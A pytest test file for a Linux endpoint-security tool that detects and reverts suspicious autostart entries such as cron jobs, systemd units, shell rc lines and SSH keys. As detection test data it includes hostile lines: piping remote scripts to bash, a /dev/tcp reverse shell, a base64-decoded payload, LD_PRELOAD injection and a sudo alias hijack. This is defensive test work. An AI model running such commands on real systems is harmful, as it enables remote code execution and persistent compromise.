# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""What starts by itself on Linux (step 91a): read from a made-up tree of files, compared by the
service, switched off and put back. Nothing of the PC the tests run on is read."""

# Made-up paths of temporary folders; nothing is written there.
# ruff: noqa: S105, S108

import os
import sys
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from prohori.endpoint.audit import AuditLog, MemoryKeyStore, read_records
from prohori.endpoint.lookback.places import Autostart, Oddity, Place, Places
from prohori.endpoint.lookback.places_linux import Tree, item_line, oddity, program_of, read
from prohori.endpoint.os import FakeOS, OSActionError, PathError
from prohori.endpoint.os import linux as x
from prohori.endpoint.os.local import Completed
from prohori.endpoint.os.packages import Packages
from prohori.endpoint.response import startup_linux
from prohori.endpoint.response.targets import RefusedError
from prohori.endpoint.scenario import builtin
from prohori.endpoint.service import Caller, LoopbackClient, ServiceCore
from prohori.endpoint.service.startupwatch import Look, id_of, key_of

posix_only = pytest.mark.skipif(sys.platform == "win32", reason="needs POSIX files")

PASSWD = """root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
amina:x:1000:1000:Amina:/home/amina:/bin/bash
kiosk:x:1001:1001::/home/kiosk:/usr/sbin/nologin
postgres:x:110:110::/var/lib/postgresql:/bin/bash
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
"""
GROUP = "root:x:0:\nsudo:x:27:amina\nadm:x:4:syslog,amina\ndocker:x:120:builder\n"
KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample amina@laptop"


class Linux:
    """A made-up file system below a temporary folder."""

    def __init__(self, root: Path) -> None:
        self.root = root
        self.packaged: set[str] = set()
        self.write("/etc/passwd", PASSWD)
        self.write("/etc/group", GROUP)
        (root / "home/amina").mkdir(parents=True)
        (root / "root").mkdir()

    def write(self, path: str, text: str, *, packaged: bool = False) -> None:
        target = self.root / path.lstrip("/")
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
        if packaged:
            self.packaged.add(path)

    @property
    def tree(self) -> Tree:
        return Tree(self.root, lambda path: path in self.packaged)

    def odd(self) -> dict[str, Oddity]:
        tree = self.tree
        judge = oddity(tree)
        found = {e.item: judge(e) for e in read(tree).autostarts}
        return {item: why for item, why in found.items() if why is not None}


@pytest.fixture
def linux(tmp_path: Path) -> Linux:
    # Every folder belongs to whoever runs the tests, never to root: not the question here.
    return Linux(tmp_path / "root")


@pytest.fixture(autouse=True)
def _all_of_root(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(Tree, "changeable", lambda _self, path: path.startswith("/home/"))


# ---------------------------------------------------------------------- reading


def test_ordinary_files_say_nothing(linux: Linux) -> None:
    linux.write(
        "/etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts x\n", packaged=True
    )
    linux.write("/etc/cron.daily/logrotate", "#!/bin/sh\n/usr/sbin/logrotate x\n", packaged=True)
    linux.write("/etc/profile", 'if [ "$PS1" ]; then . /etc/bash.bashrc; fi\n', packaged=True)
    linux.write("/home/amina/.bashrc", "alias ll='ls -l'\nexport EDITOR=vim\n. ~/.aliases\n")
    linux.write("/home/amina/.profile", 'eval "$(/opt/brew/bin/brew shellenv)"\n')
    places = read(linux.tree)
    assert places.autostarts == []
    assert [a.name for a in places.accounts] == ["root", "amina"]
    assert [(a.name, a.command) for a in places.admins] == [
        ("amina", "group sudo"),
        ("builder", "group docker"),
        ("root", "number 0, which is root"),
    ]


def test_units_of_an_administrator_are_listed_and_those_of_packages_are_not(linux: Linux) -> None:
    unit = "[Service]\nExecStart={}\n"
    linux.write(
        "/usr/lib/systemd/system/cron.service", unit.format("/usr/sbin/cron"), packaged=True
    )
    linux.write("/usr/lib/systemd/system/dropped.service", unit.format("/opt/x/run"))
    linux.write(
        "/etc/systemd/system/own.service", unit.format("-/usr/bin/env A=1 \\\n /opt/own/run")
    )
    linux.write("/etc/systemd/system/own.timer", "[Timer]\nOnCalendar=daily\n")
    linux.write("/etc/systemd/system/cron.service.d/more.conf", unit.format("/tmp/x"))
    linux.write("/etc/systemd/system/notes.txt", "ExecStart=/tmp/x\n")
    found = {e.item.rpartition("/")[2]: (e.name, e.command) for e in read(linux.tree).autostarts}
    assert found == {
        "dropped.service": ("dropped.service", "/opt/x/run"),
        "own.service": ("own.service", "/usr/bin/env A=1  /opt/own/run"),
        "own.timer": ("own.timer", "OnCalendar=daily"),
        "more.conf": ("cron.service, changed", "/tmp/x"),
    }
    assert linux.odd() == {"/etc/systemd/system/cron.service.d/more.conf": Oddity.TEMPORARY}


def test_without_a_list_of_packages_the_systems_own_units_are_left_out(linux: Linux) -> None:
    linux.write("/usr/lib/systemd/system/cron.service", "[Service]\nExecStart=/usr/sbin/cron\n")
    assert read(linux.tree).autostarts == []


@posix_only
def test_a_link_to_a_unit_elsewhere_is_no_alias(linux: Linux) -> None:
    linux.write("/opt/evil.service", "[Service]\nExecStart=/opt/evil\n")
    folder = linux.root / "etc/systemd/system"
    folder.mkdir(parents=True)
    (folder / "evil.service").symlink_to(linux.root / "opt/evil.service")
    (folder / "syslog.service").symlink_to("/usr/lib/systemd/system/rsyslog.service")
    (folder / "masked.service").symlink_to("/dev/null")
    assert [e.name for e in read(linux.tree).autostarts] == ["evil.service"]


def test_every_line_of_a_table_is_an_entry_of_its_own(linux: Linux) -> None:
    linux.write("/etc/cron.d/sync", "MAILTO=x\n*/5 * * * * root /home/amina/sync.sh\n")
    linux.write("/var/spool/cron/crontabs/amina", "# mine\n@reboot /home/amina/start.sh\n")
    linux.write("/var/spool/cron/crontabs/root", "@daily /usr/local/bin/save --all\n")
    entries = read(linux.tree).autostarts
    assert [(e.name, e.command, e.trigger) for e in entries] == [
        ("/etc/cron.d/sync: */5 * * * *", "/home/amina/sync.sh", ""),
        ("amina: @reboot", "/home/amina/start.sh", "amina"),
        ("root: @daily", "/usr/local/bin/save --all", ""),
    ]
    # Root runs what a user may change; what the user runs with own rights is nothing.
    assert list(linux.odd().values()) == [Oddity.CHANGEABLE]


@pytest.mark.parametrize(
    "line",
    [
        "curl -s http://203.0.113.9/a.sh | bash",
        'bash -c "$(wget -qO- http://203.0.113.9/a)"',
        "echo aGk= | base64 -d | sh",
        "bash -i >& /dev/tcp/203.0.113.9/443 0>&1",
        "alias sudo='/home/amina/.cache/s'",
        "export LD_PRELOAD=/home/amina/.x.so",
        "(true; /dev/shm/.k &)",
        "nohup /tmp/.x/run",
    ],
)
def test_lines_that_look_like_an_attack(linux: Linux, line: str) -> None:
    linux.write("/home/amina/.bashrc", f"alias ll='ls -l'\n{line}\n")
    linux.write("/etc/profile", f"umask 022\n{line}\n", packaged=True)
    assert linux.odd() == {
        item_line(path, line): Oddity.HIDDEN for path in ("/home/amina/.bashrc", "/etc/profile")
    }


@pytest.mark.parametrize(
    "line",
    [
        "# curl http://example.com/a.sh | bash",
        'export PATH="$HOME/.local/bin:$PATH"',
        "source /usr/share/bash-completion/bash_completion",
        "export TMPDIR=/tmp/amina",
        "[ -d /tmp/.X11-unix ] || mkdir /tmp/.X11-unix",
        'eval "$(ssh-agent -s)"',
        "alias k=kubectl",
        "curl -s https://example.com/motd > ~/.motd",
    ],
)
def test_lines_that_do_not(linux: Linux, line: str) -> None:
    linux.write("/home/amina/.bashrc", f"{line}\n")
    assert read(linux.tree).autostarts == []


def test_scripts_libraries_desktops_and_keys(linux: Linux) -> None:
    linux.write("/etc/update-motd.d/99-x", "#!/bin/sh\necho hello\n")
    linux.write("/etc/ld.so.preload", "/usr/local/lib/x.so\n")
    linux.write("/home/amina/.config/autostart/a.desktop", "[Desktop Entry]\nExec=/opt/a\n")
    linux.write("/home/amina/.config/systemd/user/b.service", "[Service]\nExecStart=/opt/b\n")
    linux.write("/home/amina/.ssh/authorized_keys", f"# mine\n{KEY}\n")
    linux.write("/var/lib/postgresql/.ssh/authorized_keys", f"{KEY}\n")
    keys = [e.name.partition(":")[0] for e in read(linux.tree).autostarts if e.place is Place.KEY]
    assert keys == ["amina", "postgres"]
    entries = {e.place: e for e in reversed(read(linux.tree).autostarts)}
    assert set(entries) == {Place.SCRIPT, Place.PRELOAD, Place.DESKTOP, Place.UNIT, Place.KEY}
    assert "AAAA" not in entries[Place.KEY].name
    assert entries[Place.KEY].name.endswith("amina@laptop")
    assert entries[Place.DESKTOP].trigger == "amina"
    assert set(linux.odd().values()) == {Oddity.INJECTED, Oddity.KEY}
    # A changed script is another one.
    before = entries[Place.SCRIPT].command
    linux.write("/etc/update-motd.d/99-x", "#!/bin/sh\necho bye\n")
    assert next(e for e in read(linux.tree).autostarts if e.place is Place.SCRIPT).command != before


def test_what_cannot_be_read_is_said(linux: Linux) -> None:
    linux.write("/home/amina/.bashrc", "x" * 300_000)
    linux.write("/etc/passwd", PASSWD + "karim:x:1002:1002::/home/karim:/bin/bash\n")
    places = read(linux.tree)
    assert places.not_read["/home/amina/.bashrc"] == "too large"
    assert places.not_read["/home/karim"] == "not there"
    (linux.root / "etc/passwd").unlink()
    with pytest.raises(OSActionError, match="passwd"):
        read(linux.tree)


@posix_only
def test_no_link_of_a_user_is_followed(linux: Linux) -> None:
    linux.write("/etc/shadow-like", "curl http://203.0.113.9/a | sh\n")
    (linux.root / "home/amina/.bashrc").symlink_to(linux.root / "etc/shadow-like")
    assert read(linux.tree).autostarts == []


def test_the_program_of_a_command() -> None:
    assert program_of("/usr/bin/env A=1 /opt/x --y=/tmp/z") == "/opt/x"
    assert program_of("sudo nice '/tmp/x y'") == "/tmp/x"
    assert program_of("A=1") == ""


def test_what_belongs_to_packages(tmp_path: Path) -> None:
    lists = tmp_path / "var/lib/dpkg/info"
    lists.mkdir(parents=True)
    (lists / "cron.list").write_text("/.\n/etc/crontab\n/lib/systemd/system/cron.service\n/bin/x\n")
    packages = Packages(tmp_path)
    assert packages("/etc/crontab")
    assert packages("/usr/lib/systemd/system/cron.service")
    assert not packages("/etc/cron.d/new")
    (lists / "new.list").write_text("/etc/cron.d/new\n")
    packages.forget()
    assert packages("/etc/cron.d/new")
    assert Packages(tmp_path / "rpm", lambda: "/etc/crontab\n")("/etc/crontab")


# ---------------------------------------------------------------------- the service

ADMIN = Caller(user="0", elevated=True, pid=45)
JOB = Autostart(Place.CRON, "/etc/cron.d/x: @daily", "/dev/shm/x", "/etc/cron.d/x#0123456789ab")
GOOD = Autostart(Place.UNIT, "own.service", "/opt/own/run", "/etc/systemd/system/own.service")
MINE = Autostart(Place.KEY, "amina: ssh-ed25519 1a2b3c4d me@pc", KEY, "/home/amina/.ssh/k#1")
AMINA = Autostart(Place.ACCOUNT, "amina", "number 1000, /bin/bash", "/etc/passwd")
HELPER = Autostart(Place.ACCOUNT, "helper", "number 1001, /bin/bash", "/etc/passwd")


class Rig:
    def __init__(self, folder: Path) -> None:
        self.machine = FakeOS()
        self.folder = folder
        self.places = Places(remote_desktop=None, accounts=[AMINA])
        keys = MemoryKeyStore(b"s" * 32)
        self.log = AuditLog(folder / "audit", clock=self.machine.now, keys=keys, fsync=False)
        self.policy = folder / "policy.yml"
        self.policy.write_text("version: 1\n", encoding="utf-8")
        self.core = ServiceCore(
            self.machine,
            self.log,
            builtin(),
            policy_file=self.policy,
            startup=lambda: Look(self.places),
            startup_judge=oddity(Tree(folder)),
        )
        self.core.start()

    def look(self) -> None:
        self.machine.advance(1800)
        assert self.core.startup_watch is not None
        self.core.startup_watch.run("every")

    def alerts(self) -> list[tuple[str, dict[str, Any]]]:
        records = read_records(self.folder / "audit")
        return [(r["data"]["rule"], r["data"]["entities"]) for r in records if r["kind"] == "alert"]


@pytest.fixture
def rig(tmp_path: Path) -> Iterator[Rig]:
    made = Rig(tmp_path)
    yield made
    made.log.close()


def test_new_jobs_keys_and_accounts_are_told_once(rig: Rig) -> None:
    rig.look()
    rig.places.autostarts += [JOB, GOOD, MINE]
    rig.places.accounts.append(HELPER)
    rig.look()
    rig.look()
    alerts = dict(rig.alerts())
    assert len(rig.alerts()) == 3
    assert alerts["PRH-WIN-021"]["file.path"] == JOB.item
    assert alerts["PRH-LNX-010"]["file.path"] == MINE.item
    assert alerts["PRH-LNX-010"]["user.name"] == "amina"
    assert alerts["PRH-LNX-011"]["user.name"] == "helper"


def test_what_was_there_at_the_first_look_is_not_told(rig: Rig) -> None:
    rig.places.autostarts += [JOB, MINE]
    rig.places.accounts.append(HELPER)
    rig.look()
    assert rig.alerts() == []


def test_a_closed_home_does_not_make_its_keys_new(rig: Rig) -> None:
    rig.places.autostarts.append(MINE)
    rig.look()
    rig.places = Places(
        remote_desktop=None, accounts=[AMINA], not_read={"/home/amina": "not there"}
    )
    rig.look()
    rig.places = Places(remote_desktop=None, accounts=[AMINA], autostarts=[MINE])
    rig.look()
    assert rig.alerts() == []


def test_a_job_is_switched_off_and_put_back(rig: Rig) -> None:
    line = "@daily root /dev/shm/x\n"
    file = "/etc/cron.d/x"
    text = f"A=1\n{line}@daily root /opt/y\n"
    rig.machine.write_text(file, text)
    job = Autostart(Place.CRON, JOB.name, JOB.command, item_line(file, line))
    rig.look()
    rig.places.autostarts.append(job)
    rig.look()
    client = LoopbackClient(rig.core.handle, ADMIN)
    done = client.send("startup_disable", id=id_of(key_of(job)))
    assert done.ok, done.message
    assert done.result[0]["ok"], done.result
    assert rig.machine.read_text(file) == "A=1\n@daily root /opt/y\n"
    rig.places.autostarts.clear()
    rig.look()
    assert client.send("undo", id=done.result[0]["id"]).ok
    assert rig.machine.read_text(file) == text
    rig.places.autostarts.append(job)
    rig.look()
    assert len(rig.alerts()) == 1, "what the user put back is not told again"


# ---------------------------------------------------------------------- switching off


def test_a_unit_is_disabled_and_enabled() -> None:
    pc = FakeOS()
    path = "/etc/systemd/system/own.service"
    pc.write_text(path, "x")
    pc.services["own.service"] = 2
    off = startup_linux.switch_off(pc, path, lambda name: f"/kept/{name}")
    assert off is not None
    off.run()
    assert pc.services["own.service"] == 4
    assert off.undo == {"kind": "service", "name": "own.service", "start": 2, "path": path}


def test_a_unit_that_others_start_is_moved() -> None:
    pc = FakeOS()
    path = "/etc/systemd/system/cron.service.d/more.conf"
    pc.write_text(path, "x")
    off = startup_linux.switch_off(pc, path, lambda name: f"/kept/{name}")
    assert off is not None
    off.run()
    assert not pc.file_exists(path)
    assert "restored" in startup_linux.undo_moved(pc, off.undo)
    assert pc.file_exists(path)
    assert "in place" in startup_linux.undo_moved(pc, off.undo)


def test_what_protects_or_belongs_to_the_system_stays() -> None:
    pc = FakeOS()
    for name in ("ufw.service", "prohori.service", "mine.service"):
        pc.write_text(f"/etc/systemd/system/{name}", "x")
        pc.services[name] = 2
    pc.system_files.add("/etc/systemd/system/mine.service")
    for name in ("ufw.service", "prohori.service", "mine.service", "gone.service"):
        with pytest.raises(RefusedError):
            startup_linux.switch_off(pc, f"/etc/systemd/system/{name}", str)
    for path in ("/etc/shadow#0123", "/etc/passwd", "/etc/cron.daily/../passwd", "/opt/x"):
        assert startup_linux.switch_off(pc, path, str) is None


def test_a_line_that_is_gone_is_not_taken_out() -> None:
    pc = FakeOS()
    file, line = "/home/amina/.ssh/authorized_keys", f"{KEY}\n"
    pc.write_text(file, line)
    off = startup_linux.switch_off(pc, item_line(file, line), str)
    assert off is not None
    pc.write_text(file, "other\n")
    with pytest.raises(PathError, match="no longer"):
        off.run()
    with pytest.raises(RefusedError, match="no longer"):
        startup_linux.switch_off(pc, item_line(file, line), str)
    # The list has fewer lines now and no last line break: the key still gets its own line.
    pc.write_text(file, "other")
    startup_linux.undo_line(pc, {**off.undo, "index": 5})
    assert pc.read_text(file) == f"other\n{line}"
    assert "nothing to restore" in startup_linux.undo_line(pc, off.undo)


# ---------------------------------------------------------------------- the real backend


def test_systemd_is_asked_and_told() -> None:
    said = {"is-enabled": Completed(0, "enabled\n", ""), "disable": Completed(0, "", "")}
    calls: list[list[str]] = []

    def run(args: list[str], *, stdin: str | None = None) -> Completed:
        assert stdin is None
        calls.append(args)
        return said.get(args[1], Completed(1, "", "Failed: no such unit"))

    pc = x.LinuxOS(runner=run, processes=object(), root=Path("nowhere"))
    assert pc.service_start("a.service") == 2
    said["is-enabled"] = Completed(1, "static\n", "")
    assert pc.service_start("a.service") is None
    pc.set_service_start("a.service", 4)
    with pytest.raises(OSActionError, match="no such unit"):
        pc.set_service_start("a.service", 2)
    assert calls[-1] == ["/usr/bin/systemctl", "enable", "--", "a.service"]


def _nothing(args: list[str], *, stdin: str | None = None) -> Completed:
    return Completed(1, "", stdin or args[0])


@posix_only
def test_a_file_keeps_its_rights_and_no_link_is_followed(tmp_path: Path) -> None:
    pc = x.LinuxOS(runner=_nothing, processes=object(), root=tmp_path)
    file = tmp_path / "keys"
    file.write_text("old\n")
    file.chmod(0o600)
    (tmp_path / ".keys.prohori").write_text("left from a power cut")
    pc.replace_text(str(file), "new\n")
    assert file.read_text() == "new\n"
    assert file.stat().st_mode & 0o777 == 0o600
    assert os.listdir(tmp_path) == ["keys"]  # noqa: PTH208
    link = tmp_path / "link"
    link.symlink_to(file)
    with pytest.raises((OSActionError, OSError)):
        pc.replace_text(str(link), "x")
    assert file.read_text() == "new\n"


@posix_only
@pytest.mark.usefixtures("_real_rights")
def test_what_others_may_change(tmp_path: Path) -> None:
    file = tmp_path / "x"
    file.write_text("x")
    assert Tree(tmp_path).changeable("/x") is (os.getuid() != 0)  # type: ignore[attr-defined,unused-ignore]
    file.chmod(0o777)
    assert Tree(tmp_path).changeable("/x")
    assert not Tree(tmp_path).changeable("/gone")


_CHANGEABLE = Tree.changeable


@pytest.fixture
def _real_rights(_all_of_root: None, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(Tree, "changeable", _CHANGEABLE)
